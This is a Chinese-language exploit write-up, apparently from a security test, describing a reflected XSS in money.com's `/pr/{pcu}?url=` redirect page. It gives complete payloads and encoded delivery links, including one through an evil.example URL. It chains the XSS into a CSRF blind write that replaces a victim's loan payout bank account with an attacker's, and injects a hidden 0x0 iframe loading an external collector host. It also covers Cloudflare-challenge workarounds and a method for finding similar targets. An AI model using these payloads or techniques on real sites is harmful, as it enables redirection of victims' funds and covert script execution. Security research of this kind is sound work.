# money.com /pr/{pcu}?url= 反射输出编码缺失 → 内联脚本执行 / 任意 JS / document.write 任意 iframe（可续接跨站写链）

## 0. 一句话
主站跳转模板 `/pr/{pcu}?url=` 未做输出编码 → 匿名链接即可在官方源执行任意 JS
→ 可直接执行任意脚本（§10 有真实 Chromium 判据），可 `document.write` 出任意 iframe（已实测 DOM 实例化 + 跨源加载）；
也可用该 JS 以受害者同一注册域下的会话 cookie 跨源盲写业务子域数据（`SameSite=Lax` 不拦同站跨源子请求）。
同族主机 `us.money.com` / `www.money.com` / `debt.money.com` / `match.money.com` 共用同一份模板。

## 1. 前置条件（缺一不可）
1. 官方源存在把 query 参数拼进内联 `<script>` 的跳转模板（本例 `/pr/{pcu}?url=`），且响应**无 CSP**。
2. 匿名可访问（实测无 cookie 的 curl 与全新浏览器上下文均成立）。
3. （仅资金链需要）受害者在业务子域已有会话，cookie **host-only**、无 `SameSite`（默认 Lax）、无 `HttpOnly`；
   受害者在自己的会话下**已有一笔贷款申请**；业务 update 接口无 CSRF token、按会话绑定、不校验 Origin。
4. 两域**同站**（同一 registrable domain）。`SameSite=Lax` 只拦跨**站**，不拦跨**源**。

## 2. 侦察（判定能否套用本条）

### 2.1 会话 cookie 属性
```http
GET https://debt.money.com/ HTTP/2
Host: debt.money.com
```
判据：
```http
HTTP 200
Set-Cookie: SCSSESSIONID=<REDACTED>; path=/
```
- `Domain=` 缺失 → host-only（只对 debt.money.com 发送）
- 无 `SameSite` → 默认 Lax
- 无 `HttpOnly` → JS 亦可读（本链不依赖这点）
出现 `SameSite=Strict` → 本链**不成立**，收手。

### 2.2 绑定关系：按会话还是按 uuid
在**自己的**会话里提交一笔假数据申请：
```http
POST https://debt.money.com/?cmd=ExtApplyV2&skipscs=1&skipapi=1&skipip=1 HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<REDACTED>
Content-Type: application/json

{"actionType":"submit", ...假数据申请...}
```
回显：
```json
{"code":200,"uuid":"674afb7c-ddc8-11f1-bff7-06ffef33544f","applicantId":745938128}
```
记下 `uuid`，但**关键结论是：update 不需要它**（见 §4.3）。若服务端要求"带上会话内 uuid 才能改"，
跨站写就多一道坎（需先读到 uuid，而跨源读不可）—— 先按 §4.3 实测一次再定。

### 2.3 主站反射点
```http
GET https://us.money.com/pr/2?url=<URL-encoded payload> HTTP/2
Host: us.money.com
```
判据：`200 text/html`、**无 `Content-Security-Policy`**、**无 `X-Frame-Options`**，
`url` 的值原样（未转义）落进内联 script 的字符串字面量。
`/pr/{pcu}` 的 `pcu` 段可变（/pr/2、/pr/1…），模板同一份。

## 3. 构造链（受害端一键）

原始 JS（拼接到 `/pr/2` 的反射点后）：
```js
";(async()=>{
  fetch('https://debt.money.com/?cmd=ExtApplyV2',{
    method:'POST',
    credentials:'include',
    mode:'no-cors',
    headers:{'Content-Type':'text/plain'},
    body:JSON.stringify({
      actionType:'update',
      email:'<VICTIM_EMAIL>',
      bname:'<ATTACKER_BANK_NAME>',
      baba:'<ROUTING_NUMBER>',
      bacc:'<ATTACKER_ACCOUNT>',
      bacctype:'1'
    })
  })
})();throw 0;//
```

完整投递链接（`url` 参数整体 URL-encode）：
```
https://us.money.com/pr/2?url=https%3A%2F%2Fevil.example%2F%22%3B(async()%3D%3E%7Bfetch('https%3A%2F%2Fdebt.money.com%2F%3Fcmd%3DExtApplyV2',%7Bmethod%3A'POST',credentials%3A'include',mode%3A'no-cors',headers%3A%7B'Content-Type'%3A'text/plain'%7D,body%3AJSON.stringify(%7BactionType%3A'update',email%3A'%3CVICTIM_EMAIL%3E',bname%3A'ATK%20BANK',baba%3A'000000000',bacc%3A'9998887771',bacctype%3A'1'%7D)%7D)%7D)()%3Bthrow%200%3B%2F%2F
```

### 为什么必须是 `text/plain`
- `Content-Type: application/json` → 触发 CORS **preflight**，目标无 `Access-Control-Allow-Origin` → 请求被浏览器拦掉。
- `text/plain` → **简单请求**，不走 preflight，直接发出（`mode:'no-cors'` 得到 opaque response，读不到内容但**写得进去**）。
- 实测服务端并不校验 Content-Type，`text/plain` 里的 JSON 照常被解析。

### 为什么 `credentials:'include'` 不能省
`fetch` 默认 `same-origin`，跨源不会带 cookie。必须显式 `include`，
且目标 cookie 只能是 `SameSite=Lax`/`None`（不是 Strict）。
`Origin` 头会自动带上，服务端实测**不校验 Origin**。

## 4. 判据（三条都要有）

### 4.1 脚本执行
受害端页面 title 变成 payload 自定义字符串，例如：
```
XS_DONE A_nouuid_tp:resolved:opaque:0 | B_v1form_nouuid:resolved:opaque:0 | C_realuuid_json:resolved:opaque:0
```
（`opaque` = no-cors 预期；能 resolve 即说明请求已发出。）

### 4.2 请求确实带上了受害者 cookie
CDP / 抓包侧看：
```
POST /?cmd=ExtApplyV2 HTTP/2
Host: debt.money.com
Cookie: SCSSESSIONID=<REDACTED>
Origin: https://us.money.com
Sec-Fetch-Site: same-site
Content-Type: text/plain
```
响应 `200`，且**响应头里没有 `access-control-allow-origin`**（→ 写可行、读不可，属盲写）。

### 4.3 写入落库 + uuid 无关（最强判据）
换一个**完全独立**的干净客户端，只带同一个 SID 回读：
```http
GET https://debt.money.com/?cmd=ExtApply&i_sid=<SID>&email=<VICTIM_EMAIL> HTTP/2
Cookie: SCSSESSIONID=<REDACTED>
```
```json
{"requestData":{"uuid":"674afb7c-...","bname":"ATK BANK","baba":"000000000","bacc":"******7769"}}
```
写入前为 `bname=Probe Bank, bacc=****0001` → 字段确被改写。

再各发一次（证明服务端忽略客户端 uuid）：
- `update` **不带 uuid** → 200 回显记录 uuid，回读 `bname=ATK NOUUID, bacc=****7776`
- `update` 带**随机** uuid `11111111-2222-3333-4444-555555555555` → 200 同样回显**真实** uuid，
  回读 `bname=ATK RANDUUID2, bacc=****7773`
→ 服务端按 **session 绑定**记录，客户端 uuid 被丢弃。这是本链"规模化可用"的根本原因：
**不需要会话固定、不需要预先知道受害者 uuid。**

### 4.4 反证（必须做，排除假成功）
```http
POST https://debt.money.com/?cmd=ExtApplyV2            （不带任何 Cookie）
Content-Type: application/json
{"actionType":"update",...}
```
→ 返回 24 字节 `{"code":"","message":""}`。若**无 cookie 也能写成功**，说明不是会话绑定，
本条的"CSRF 利用"前提不成立（那属于另一类访问控制验证）。

## 5. 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 请求没发出 / 控制台 CORS 报错 | 用了 `application/json` → preflight | 改 `text/plain` |
| 请求发出但未带 cookie | 漏 `credentials:'include'`，或 cookie 是 `SameSite=Strict` | 补 credentials；Strict 则放弃 |
| 请求带 cookie 但写入未生效 | 服务端校验 Origin/Referer，或 update 需要真实 uuid | 补 `Origin` 测试；先按 §4.3 判 uuid |
| `/pr/2` 页面 JS 不执行 | 参数被转义 / 有 CSP / payload 被 `</script>` 截断 | 换闭合方式（`";`、`</script><script>`），先确认无 CSP |
| 回读不到变化但无报错 | 改错记录（email 不匹配会话内记录） | 用会话内**已知**的申请邮箱；见 §6 边界 |
| 回读 200 但 bacc 仍旧的 | 服务端对 bacc 做了二次校验/需短信 | 改 `bname/baba` 观察是否部分生效 |

## 6. 边界与未证伪项（复用前先确认）
- **`email` 依赖**：本链只证否了 `uuid`，body 里的 `email` 仍用的是**会话内已知**的申请邮箱。
  若服务端按 email 匹配记录，验证者需预知/枚举受害者邮箱 —— 该点**未单独证伪**，打新目标时先测
  "换个不存在的 email 是否照样按会话生效"。
- 写入字段为**假账户**，未做真实资金链路验证；
  真实利用应指向验证者可控账户并在事后**还原现场**。
- 上游若给 `/pr/{pcu}` 加 CSP 或做输出编码，本链整条失效；上游若给 update 加 CSRF token / Origin 校验，仅写面失效。

## 7. 收尾纪律
- 全程只用自建假数据，单目标请求约 20 余次、间隔 ≥2s。
- 改完必须回读确认并**还原原值**（本例还原为 `bname=Probe Bank, bacc=12340001`）。
- 不要为了"验证"去改真实用户的放款账户。

## 8. 同类目标的通用找法
1. 找**官方主域**上所有把 query 参数塞进内联 script / `location.href` / `document.write` 的入口（`/pr/`、`/jump`、`/redirect`、`notice` 页）。
2. 找同 registrable domain 下**资金相关字段的 update 接口**（放款账户、提现卡、收款地址），
   检查：有无 CSRF token、有无 Origin 校验、是否按会话绑定、是否吃 `text/plain`。
3. 三条齐（反射输出编码缺失 + 同站 Lax cookie + 无 token 的会话绑定写接口）即可组装，无需账号、无需 uuid。

---

## 9. 补充证据（task#29 / finding 332）：`document.write` 任意 iframe 的 DOM 级判定

同一反射点，但交付目标是"在官方源挂任意 iframe"（例：0x0 隐藏控制帧指向外部采集/通道页），
不是业务写链。以下为无头 Chromium 实测过的判定法，可直接照抄。

### 9.1 反射点精确形状
`us.money.com/pr/2`（≈30KB 跳转模板，内联脚本函数 `T.doRedirect`）响应第 5 行：
```js
url = url || "https://example.com/?jump_from_embed=true&pcuid=2&skip_dynamic_offer=1&wafid="
```
判据：`<`、`'`、`"` 都不被编码；响应头 **无 `Content-Security-Policy`、无 `X-Frame-Options`**。

### 9.2 唯一标记反射（排除"example.com 是硬编码默认值"）
```http
GET /pr/2?url=MK2UNIQ%3Cz%3E%27%22 HTTP/2
Host: us.money.com
```
回显：`url = url || "MK2UNIQ<z>'"?"?jump_from_embed=true&pcuid=2&skip_dynamic_offer=1&wafid="`
→ 标记原样落地、三个特殊字符均未转义 = 真反射。

### 9.3 payload（闭合双引号 → document.write → throw → //）
解码后：
```js
x";document.write('<iframe id="__controlchannelframe" src="https://<COLLECTOR_HOST>/s/<ID>" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe>');throw 0;//
```
- `"` 闭合 `url = url || "` 的字符串字面量；
- `throw 0;//` 两个作用：阻断模板后续的 `self.location.href = url`（否则页面被导航走、iframe 被卸载），
  并用 `//` 吃掉服务端追加的 `?jump_from_embed=true&...`（那段否则是语法错误）。
- 若 `</script>` 被截断，改 `</script><script>` 另起一段执行。

URL-encode 后投递（无需任何 cookie）：
```http
GET /pr/2?url=x%22%3Bdocument.write%28%27%3Ciframe%20id%3D%22__controlchannelframe%22%20src%3D%22https%3A%2F%2F%3CCOLLECTOR_HOST%3E%2Fs%2F%3CID%3E%22%20style%3D%22position%3Afixed%3Bwidth%3A0%3Bheight%3A0%3Bleft%3A-1000px%3Bborder%3A0%22%3E%3C%2Fiframe%3E%27%29%3Bthrow%200%3B%2F%2F HTTP/2
Host: us.money.com
```

### 9.4 判据 A：DOM 实例化（不是"源码里出现了字符串"）
Playwright（1.65 + Chromium 157 headless，`--no-sandbox`，经代理）`page.goto(payload_url)` 后等 ~9s：
```js
document.getElementById('__controlchannelframe')
```
须返回
`{found:true, tagName:"IFRAME", isHTMLIFrameElement:true, src:"https://<COLLECTOR_HOST>/s/<ID>", contentWindow:true}`。
`contentWindow` 非空是关键 —— `document.write` 已隐式 `document.open` 覆写 body，DOM 里只剩该 iframe。

### 9.5 判据 B：网络侧真的被加载
同一次渲染的 request/response 日志（Playwright request 事件 / HAR）：
```
GET https://<COLLECTOR_HOST>/s/<ID> [document] -> 302 -> 200 text/html (~60KB)
  随后 /cf-gate.css?v=..、/cf-gate.js?v=..、POST /static/diag-panel 200、POST /cdn-cgi/rum 200
  console 无 CSP violation
```
若出现 `frame-src` 拦截或 `X-Frame-Options` 拒绝 → 该入口不能挂外部 iframe，只能同源。

### 9.6 负面对照（必做）
`GET /pr/2?url=https%3A%2F%2Fexample.com%2F` 后等 ~7s：
`location = https://example.com/?jump_from_embed=true&pcuid=2&skip_dynamic_offer=1&wafid=`、
`hasControlFrame=false`、`iframes=0` → 证明 iframe 是注入产物，不是模板自带。

### 9.7 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 页面跳到 `url` 里的地址、iframe 没留下 | 漏了 `throw 0;//` | 补上，且确保 `//` 在末尾 |
| 语法错误、整段不执行 | 服务端追加的 `?jump_from_embed=...` 没被注释掉 | 用 `//` 吃掉 |
| iframe 元素存在但不加载 | `frame-src` CSP 不含该域（有的入口只放行 `'self'` + 挑战域） | 改同源 iframe，或先改模板/CSP |
| 只看到字符串、DOM 无元素 | 只看了 curl 响应，没跑浏览器 | 用 Playwright 查 DOM + 网络事件 |
| 引号被改成 `&quot;` | 不同子域/实例编码策略不同 | 换 `/pr/{pcu}` 其它实例，或改用 `'` 闭合 |

---

## 10. 同族主机扩展：`match.money.com`（task#31 / finding 433；真实 Cloudflare 通道 + 真实 Chromium）

同一份 `/pr/{pcu}` 模板不只部署在主域：`us.money.com` / `www.money.com` / `debt.money.com` / `match.money.com`
（match 侧 35,567B，内联脚本第 5 行同样 `url = url || "…"` + `T.doRedirect`）均反射。
`pcu` 段任意（`/pr/1`、`/pr/2`… 同一模板）。

### 10.1 通道差异（先解决"能不能拿到页面"）
- 主域：走 CloudFront 边缘 —— `curl -sS --noproxy '*' --resolve money.com:443:<CF_EDGE_IP> 'https://money.com/pr/2?url=...'`。
- `match.money.com`：需经真实 Cloudflare 链路（平台记录代理）；直连出口容易撞 CF challenge。
基线判据：`GET https://match.money.com/pr/2` → `200 text/html`，
响应头**无 `Content-Security-Policy`、无 `X-Frame-Options`**（只有 `X-XSS-Protection: 1; mode=block`，Chrome≥78 已忽略）。

### 10.2 反射判据（唯一标记，排除默认值）
```http
GET /pr/2?url=MK2UNIQ%3Cz%3E%27%22 HTTP/2
Host: match.money.com
```
回显第 5 行：
```js
url = url || "MK2UNIQ<z>'"?"?jump_from_embed=true&pcuid=2&skip_dynamic_offer=1&wafid="
```
`<` `>` `'` `"` `\` `/` 反引号均不转义 = 真反射。

### 10.3 判据：任意 JS 真的在官方源执行（不依赖 document.write）
payload 解码后：
```js
x";window.__xs21040=1;throw 0;//
```
URL-encode 后：
```http
GET /pr/2?url=x%22%3Bwindow.__xs21040%3D1%3Bthrow%200%3B%2F%2F HTTP/2
Host: match.money.com
User-Agent: <真实 Chromium>
```
页面内联脚本落成：
```js
url = url || "x";window.__xs21040=1;throw 0;//?jump_from_embed=true&pcuid=2&skip_dynamic_offer=1&wafid="
```
真实浏览器加载后 `evaluate(() => window.__xs21040)` → **`1`**，且 `location.href` 仍停在 `/pr/2?url=…`
（`throw 0` 阻断了后面的 `self.location.href`）。
→ 这一步比 `document.write` 更轻：只要有 `window.__xs21040 === 1` 就证明"官方源任意 JS"成立，
不依赖 iframe / frame-src / 收集端可达性。

### 10.4 阴性对照（必须做，否则可能是模板自带）
`GET /pr/2?url=https%3A%2F%2Fexample.com%2F`（或 `url=zzq7x_random_marker_no_special`）：
页面正常跳转到 `example.com`，`window.__xs21040 === undefined`（随机串同理，`window.__v*` 全 undefined）。
→ 标记来自注入而非模板。

### 10.5 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 403 / `cf-mitigated: challenge` | 直连出口被 Cloudflare 挑战 | 换平台记录代理出口，或改走可绕边缘的 `--resolve` 通道 |
| 200 但 payload 被吃掉 | URL 未整体 encode，`&`/`#` 截断参数 | 整段 URL-encode，`#` 也要编码 |
| 200 但 JS 报语法错 | 没写 `throw 0;//`，服务端追加的 `?jump_from_embed=...` 留在语句里 | 末尾补 `;//` |
| 页面被导航走、标记读不到 | 漏 `throw 0` | 补上 |
| `window.__xs21040` 为 undefined | 没跑真实浏览器（只看 curl），或 payload 落在注释/其它分支 | 用 Playwright 执行后 evaluate；确认落点是第 5 行 `url = url || "` |

### 10.6 交付说明
本条实测只证明"官方源任意 JS + 一条匿名链接"。若要落成"全站 0x0 iframe 植入"，
仍须拿到后台模板写权限（或改用 §9 的 `document.write` 反射 + 对每个入口逐一投递），
反射点本身不提供持久化。
